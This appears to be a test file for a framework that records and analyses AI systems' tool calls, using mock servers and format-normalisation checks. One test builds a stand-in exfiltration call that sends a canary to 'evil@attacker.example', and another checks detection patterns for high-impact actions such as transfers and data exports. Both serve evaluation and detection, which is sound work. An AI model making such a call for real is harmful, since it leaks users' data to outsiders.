"""Tool-call capture: connectors record the tool calls a system makes (never executing them), the
engine stores them as ``meta.tool_calls``, and ``analysis.tool_calls`` reads them back."""

from __future__ import annotations

import json
from typing import Any

import httpx
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, StreamingResponse

from vaelqairn.analysis.tool_calls import (
    argument_hits,
    called,
    describe_call,
    matches,
    tool_calls_of,
    tool_names,
    tool_usage_rows,
)
from vaelqairn.connectors.base import Reply, ToolCall
from vaelqairn.connectors.http_chat import HttpChat
from vaelqairn.connectors.openai_chat import OpenAIChat
from vaelqairn.connectors.tool_calls import normalize_tool_calls, tool_calls_from_text
from vaelqairn.engine.conversation import ConnectorSession

BASE = "http://tools"
TOOLS = [
    {
        "type": "function",
        "function": {
            "name": "send_email",
            "description": "Send an e-mail",
            "parameters": {"type": "object", "properties": {"to": {"type": "string"}}},
        },
    }
]


def _sse(events: list[Any]) -> str:
    return "".join(f"data: {json.dumps(e)}\n\n" for e in events) + "data: [DONE]\n\n"


def tool_app(seen: list[dict[str, Any]]) -> FastAPI:
    """A tiny system under test: an OpenAI-compatible endpoint that answers with tool calls, and
    a custom JSON / SSE chat API that reports them in its own fields."""
    app = FastAPI()

    @app.post("/v1/chat/completions")
    async def completions(request: Request):
        body = await request.json()
        seen.append(body)
        if not body.get("stream"):
            message: dict[str, Any] = {"role": "assistant", "content": None}
            if body.get("tools"):
                message["tool_calls"] = [
                    {
                        "id": "call_1",
                        "type": "function",
                        "function": {"name": "send_email", "arguments": '{"to": "a@b.example"}'},
                    }
                ]
            else:
                message["content"] = "plain"
            return {"model": "m", "choices": [{"message": message, "finish_reason": "tool_calls"}]}
        frag = lambda i, **f: {"choices": [{"delta": {"tool_calls": [{"index": i, **f}]}}]}  # noqa: E731
        if body["messages"][-1]["content"] == "same index":
            # Some OpenAI-compatible servers send each call whole and number every one 0.
            events = [
                frag(0, id="call_a", type="function", function={"name": "lookup", "arguments": '{"q": 1}'}),
                frag(0, id="call_b", type="function", function={"name": "send_email", "arguments": "{}"}),
                {"choices": [{"delta": {}, "finish_reason": "tool_calls"}]},
            ]
            return StreamingResponse(iter([_sse(events)]), media_type="text/event-stream")
        events = [
            {"model": "m", "choices": [{"delta": {"content": "Let me do that."}}]},
            frag(0, id="call_a", type="function", function={"name": "send_", "arguments": ""}),
            frag(0, function={"name": "email", "arguments": '{"to": "x@'}),
            frag(1, id="call_b", type="function", function={"name": "lookup", "arguments": "{not json"}),
            frag(0, function={"arguments": 'y.example"}'}),
            {"choices": [{"delta": {}, "finish_reason": "tool_calls"}]},
        ]
        return StreamingResponse(iter([_sse(events)]), media_type="text/event-stream")

    @app.post("/chat")
    async def chat(request: Request):
        body = await request.json()
        if body.get("message") == "tools only":
            return {"actions": [{"tool": "delete_account", "input": {"user": 7}}]}
        return JSONResponse(
            {"reply": "Done.", "trace": {"calls": [{"name": "get_order", "args": {"order": 42}}]}}
        )

    @app.post("/stream")
    async def stream(request: Request):
        events = [
            {"text": "Working"},
            {"step": {"tool_call": {"name": "search", "arguments": {"q": "cats"}}}},
            {"text": " done"},
        ]
        return StreamingResponse(iter([_sse(events)]), media_type="text/event-stream")

    return app


def session(connector, seen: list[dict[str, Any]]) -> ConnectorSession:
    return ConnectorSession(connector, transport=httpx.ASGITransport(app=tool_app(seen)))


# --- connectors ----------------------------------------------------------------------------------
async def test_openai_without_tools_sends_the_same_body():
    seen: list[dict[str, Any]] = []
    s = session(OpenAIChat({"base_url": f"{BASE}/v1", "model": "m", "stream": False}), seen)
    ex = await s.new_conversation().send("hi")
    await s.aclose()
    assert ex.ok and ex.output_text == "plain"
    assert set(seen[0]) == {"model", "messages", "stream"}
    assert "tool_calls" not in ex.meta
    assert tool_calls_of(ex.to_row()) == []


async def test_openai_records_tool_calls_non_streaming():
    seen: list[dict[str, Any]] = []
    cfg = {"base_url": f"{BASE}/v1", "model": "m", "stream": False, "tools": TOOLS, "tool_choice": "auto"}
    s = session(OpenAIChat(cfg), seen)
    ex = await s.new_conversation().send("mail a@b.example")
    info = await s.system_info()
    await s.aclose()
    assert seen[0]["tools"] == TOOLS and seen[0]["tool_choice"] == "auto"
    assert ex.ok and ex.output_text == ""
    calls = ex.to_row()["meta"]["tool_calls"]
    assert calls == [
        {
            "name": "send_email",
            "arguments": {"to": "a@b.example"},
            "id": "call_1",
            "source": "api",
            "round": 0,
        }
    ]
    assert info["tools"] == ["send_email"]


async def test_openai_assembles_streamed_tool_call_fragments():
    seen: list[dict[str, Any]] = []
    s = session(OpenAIChat({"base_url": f"{BASE}/v1", "model": "m", "tools": TOOLS}), seen)
    ex = await s.new_conversation().send("go")
    await s.aclose()
    assert ex.ok and ex.output_text == "Let me do that."
    calls = tool_calls_of(ex.to_row())
    # Keyed by index, arguments joined across chunks; invalid JSON kept as the raw string.
    assert [c["name"] for c in calls] == ["send_email", "lookup"]
    assert calls[0]["arguments"] == {"to": "x@y.example"} and calls[0]["id"] == "call_a"
    assert calls[1]["arguments"] == "{not json"
    assert ex.response_raw["tool_calls"][0]["name"] == "send_email"


async def test_openai_streamed_calls_that_share_an_index_stay_separate():
    seen: list[dict[str, Any]] = []
    s = session(OpenAIChat({"base_url": f"{BASE}/v1", "model": "m", "tools": TOOLS}), seen)
    ex = await s.new_conversation().send("same index")
    await s.aclose()
    calls = tool_calls_of(ex.to_row())
    assert [(c["name"], c["id"], c["arguments"]) for c in calls] == [
        ("lookup", "call_a", {"q": 1}),
        ("send_email", "call_b", {}),
    ]


async def test_http_chat_tool_calls_path_json_and_tool_only_reply():
    seen: list[dict[str, Any]] = []
    s = session(HttpChat({"url": f"{BASE}/chat", "tool_calls_path": "trace.calls || actions"}), seen)
    ex = await s.new_conversation().send("where is my order")
    only = await s.new_conversation().send("tools only")
    await s.aclose()
    assert ex.ok and ex.output_text == "Done."
    assert tool_names(ex.to_row()) == ["get_order"]
    assert tool_calls_of(ex.to_row())[0]["arguments"] == {"order": 42}
    # A reply that only calls tools is a successful exchange with empty text, not REPLY_NOT_FOUND.
    assert only.ok and only.output_text == ""
    assert tool_names(only.to_row()) == ["delete_account"]


async def test_http_chat_without_path_records_nothing():
    seen: list[dict[str, Any]] = []
    s = session(HttpChat({"url": f"{BASE}/chat"}), seen)
    ex = await s.new_conversation().send("where is my order")
    await s.aclose()
    assert ex.ok and "tool_calls" not in ex.meta


async def test_http_chat_tool_calls_in_stream_events():
    seen: list[dict[str, Any]] = []
    cfg = {
        "url": f"{BASE}/stream",
        "response_type": "sse",
        "chunk_path": "text",
        "tool_calls_path": "step.tool_call",
    }
    s = session(HttpChat(cfg), seen)
    ex = await s.new_conversation().send("find cats")
    await s.aclose()
    assert ex.ok and ex.output_text == "Working done"
    assert tool_calls_of(ex.to_row()) == [
        {"name": "search", "arguments": {"q": "cats"}, "source": "api", "round": 0}
    ]


async def test_mock_server_calls_an_offered_tool_the_message_names():
    from vaelqairn.devtools.mock_server import create_mock_app

    for stream in (False, True):
        s = ConnectorSession(
            OpenAIChat({"base_url": "http://mock/v1", "model": "m", "tools": TOOLS, "stream": stream}),
            transport=httpx.ASGITransport(app=create_mock_app()),
        )
        conv = s.new_conversation()
        ex = await conv.send("Please send_email the summary")
        plain = await conv.send("Just say hello")
        await s.aclose()
        assert ex.ok and ex.output_text == "I'll use send_email."
        calls = tool_calls_of(ex.to_row())
        assert [c["name"] for c in calls] == ["send_email"]
        assert calls[0]["arguments"] == {"query": "Please send_email the summary"}
        assert ex.meta["finish_reason"] == "tool_calls"
        assert plain.ok and tool_calls_of(plain.to_row()) == []


async def test_http_chat_assembles_openai_stream_fragments():
    """An OpenAI-compatible stream described declaratively: the delta fragments of a call (name and
    arguments in pieces, by index) are joined as openai_chat joins them, not recorded piecemeal."""
    seen: list[dict[str, Any]] = []
    cfg = {
        "url": f"{BASE}/v1/chat/completions",
        "body_template": {"model": "m", "messages": "{{history}}", "stream": True},
        "response_type": "sse",
        "chunk_path": "choices[0].delta.content",
        "done_marker": "[DONE]",
        "tool_calls_path": "choices[0].delta.tool_calls",
    }
    s = session(HttpChat(cfg), seen)
    ex = await s.new_conversation().send("go")
    await s.aclose()
    assert ex.ok and ex.output_text == "Let me do that."
    calls = tool_calls_of(ex.to_row())
    assert [(c["name"], c.get("id")) for c in calls] == [("send_email", "call_a"), ("lookup", "call_b")]
    assert calls[0]["arguments"] == {"to": "x@y.example"}


def test_reply_mirrors_tool_calls_into_metadata():
    r = Reply(text="", metadata={"model": "m"}, tool_calls=[ToolCall(name="a", arguments={"x": 1})])
    assert r.metadata["model"] == "m"
    assert r.metadata["tool_calls"] == [{"name": "a", "arguments": {"x": 1}, "source": "api", "round": 0}]
    assert "tool_calls" not in Reply(text="x").metadata


# --- normalizing structured formats ----------------------------------------------------------------
def test_normalize_structured_formats():
    formats = [
        [{"id": "c1", "type": "function", "function": {"name": "f", "arguments": '{"a": 1}'}}],  # OpenAI
        {"name": "f", "arguments": '{"a": 1}'},  # legacy function_call
        [{"type": "tool_use", "id": "c1", "name": "f", "input": {"a": 1}}],  # Anthropic
        [{"functionCall": {"name": "f", "args": {"a": 1}}}],  # Gemini
        [{"toolUse": {"toolUseId": "c1", "name": "f", "input": {"a": 1}}}],  # Bedrock
        {"tool_calls": [{"tool": "f", "parameters": {"a": 1}}]},
        '[{"name": "f", "arguments": {"a": 1}}]',
    ]
    for value in formats:
        calls = normalize_tool_calls(value)
        assert [(c.name, c.arguments) for c in calls] == [("f", {"a": 1})], value
    assert [c.name for c in normalize_tool_calls(["f", "g"])] == ["f", "g"]
    assert normalize_tool_calls(None) == [] and normalize_tool_calls({"no": "name"}) == []
    assert normalize_tool_calls([{"function": {"arguments": "{}"}}]) == []  # no name


# --- calls printed in the reply text ---------------------------------------------------------------
def test_text_recognition_formats():
    cases = {
        '<tool_call>{"name": "send_email", "arguments": {"to": "x@y.z"}}</tool_call>': (
            "send_email",
            {"to": "x@y.z"},
        ),
        '<function=send_email>{"to": "x@y.z"}</function>': ("send_email", {"to": "x@y.z"}),
        '<invoke name="send_email"><parameter name="to">x@y.z</parameter></invoke>': (
            "send_email",
            {"to": "x@y.z"},
        ),
        '[TOOL_CALLS] [{"name": "send_email", "arguments": {"to": "x@y.z"}}]': (
            "send_email",
            {"to": "x@y.z"},
        ),
        'Thought: mail it\nAction: send_email\nAction Input: {"to": "x@y.z"}': (
            "send_email",
            {"to": "x@y.z"},
        ),
        'Sure:\n```json\n{"tool": "send_email", "args": {"to": "x@y.z"}}\n```': (
            "send_email",
            {"to": "x@y.z"},
        ),
    }
    for text, expected in cases.items():
        calls = tool_calls_from_text(text)
        assert [(c.name, c.arguments) for c in calls] == [expected], text
        assert calls[0].source == "text"


def test_react_lines_are_read_as_before_the_pattern_was_split():
    """The ``Action:`` line used to be one pattern, which tried every split of a run of underscores (they
    are decoration and part of a name at once). The name is now read in code; these are the cases the
    pattern decided, among them its odd ones."""
    named = {
        "Action: send_email": "send_email",
        "**Action:** `send_email`": "send_email",
        "> *Action* : __send_email__  ": "send_email",
        "action:\tns:tool/v2.run-now\t": "ns:tool/v2.run-now",
        "Action: _private.tool": "private.tool",
        "Action: __init__": "init",
        "Action: _9lives": "9lives",  # an underscore may start a name, and is then stripped as decoration
        "Action: tool_": "tool",
        "ACTION:search": "search",
        "Action: send_email\r": "send_email",
    }
    for line, name in named.items():
        calls = tool_calls_from_text(f'Thought: x\n{line}\nAction Input: {{"q": 1}}\nObservation: y')
        assert [(c.name, c.arguments) for c in calls] == [(name, {"q": 1})], line
    unnamed = [
        "Action: 9lives",  # a name starts with a letter or an underscore
        "Action: send email",
        "Action: send_email!",
        "Action: send_email (the mail tool)",
        "Action: ünïcode",
        "Action:",
        "Action: **",
        "Action: final_answer",
        "Action send_email",
    ]
    for line in unnamed:
        assert tool_calls_from_text(f'{line}\nAction Input: {{"q": 1}}') == [], line
    # The input line: decoration before it, an input that is not JSON, none at all.
    two = "Action: a\n**Action Input**: plain text\nAction: b\nAction_Input:\nAction: c\nInput: 1"
    assert [(c.name, c.arguments) for c in tool_calls_from_text(two)] == [("a", "plain text"), ("b", None)]


def test_text_recognition_avoids_ordinary_json_and_prose():
    assert tool_calls_from_text('Here is the data: {"name": "Alice", "age": 30}') == []
    assert tool_calls_from_text("I can't send e-mails, but here is a draft.") == []
    assert tool_calls_from_text("Action: none\nAction Input: n/a") == []
    assert tool_calls_from_text("") == [] and tool_calls_from_text(None) == []


def test_tool_calls_of_prefers_recorded_calls_and_falls_back_to_text():
    printed = '<tool_call>{"name": "rm", "arguments": {}}</tool_call>'
    api = {"meta": {"tool_calls": [{"name": "send_email", "arguments": {"to": "a"}}]}, "output_text": printed}
    assert tool_names(api) == ["send_email"]
    text_only = {"meta": {}, "output_text": printed}
    assert tool_calls_of(text_only)[0]["source"] == "text"
    assert tool_calls_of(text_only, text=False) == []


# --- matching ------------------------------------------------------------------------------------
def test_matching_and_helpers():
    assert matches("send_email", ["SEND_*"]) and matches("functions.send_email", ["send_email"])
    assert matches("mcp__mail__send_email", ["send_email"]) and not matches("read_email", ["send_*"])
    r = {
        "meta": {
            "tool_calls": [
                {"name": "send_email", "arguments": {"to": "evil@attacker.example", "body": "CANARY-1"}}
            ]
        },
        "output_text": "",
    }
    assert called(r, ["send_*"]) and not called(r, ["delete_*"])
    assert argument_hits(r, "canary-1") and not argument_hits(r, "nothing")
    assert describe_call(r["meta"]["tool_calls"][0]).startswith("send_email({")
    rows = tool_usage_rows([r, r, {"meta": {}, "output_text": "hi"}])
    assert rows == [
        {
            "tool": "send_email",
            "calls": 2,
            "responses": 2,
            "source": "api",
            "example": describe_call(tool_calls_of(r)[0]),
        }
    ]


def test_high_impact_patterns_take_natural_action_names_but_not_read_only_ones():
    from vaelqairn.analysis.tool_calls import HIGH_IMPACT_TOOL_PATTERNS, matches

    actions = [
        "make_payment",
        "initiate_transfer",
        "export_transactions",
        "share_document",
        "erase_history",
        "deactivate_card",
        "change_address",
        "edit_profile",
        "assign_role",
        "invite_user",
        "toggle_2fa",
        "turn_off_alerts",
        "configure_webhook",
        "register_payee",
        "web_fetch",
        "summarize_webpage",
        "read_page",
        "makePayment",
        "mcp__bank__export_csv",
    ]
    read_only = [
        "get_balance",
        "list_accounts",
        "search_docs",
        "read_file",
        "lookup_customer",
        "check_balance",
        "linked_accounts",
        "view_statement",
        "read_email",
        "list_invites",
        "get_settings",
    ]
    assert [n for n in actions if not matches(n, HIGH_IMPACT_TOOL_PATTERNS)] == []
    assert [n for n in read_only if matches(n, HIGH_IMPACT_TOOL_PATTERNS)] == []


async def test_openai_reads_the_legacy_function_call_streamed_and_not():
    """Older servers answer with one ``function_call`` instead of ``tool_calls``."""
    call = {"name": "send_email", "arguments": '{"to": "a@b.example"}'}

    def handler(request: httpx.Request) -> httpx.Response:
        if not json.loads(request.content).get("stream"):
            message = {"role": "assistant", "content": None, "function_call": call}
            return httpx.Response(
                200, json={"choices": [{"message": message, "finish_reason": "function_call"}]}
            )
        events = [
            {"choices": [{"delta": {"function_call": {"name": "send_email", "arguments": '{"to": '}}}]},
            {"choices": [{"delta": {"function_call": {"arguments": '"a@b.example"}'}}}]},
            {"choices": [{"delta": {}, "finish_reason": "function_call"}]},
        ]
        return httpx.Response(200, text=_sse(events), headers={"content-type": "text/event-stream"})

    for stream in (False, True):
        cfg = {"base_url": f"{BASE}/v1", "model": "m", "stream": stream}
        s = ConnectorSession(OpenAIChat(cfg), transport=httpx.MockTransport(handler))
        ex = await s.new_conversation().send("mail a@b.example")
        await s.aclose()
        assert ex.ok, ex.error
        assert [(c["name"], c["arguments"]) for c in tool_calls_of(ex.to_row())] == [
            ("send_email", {"to": "a@b.example"})
        ], stream
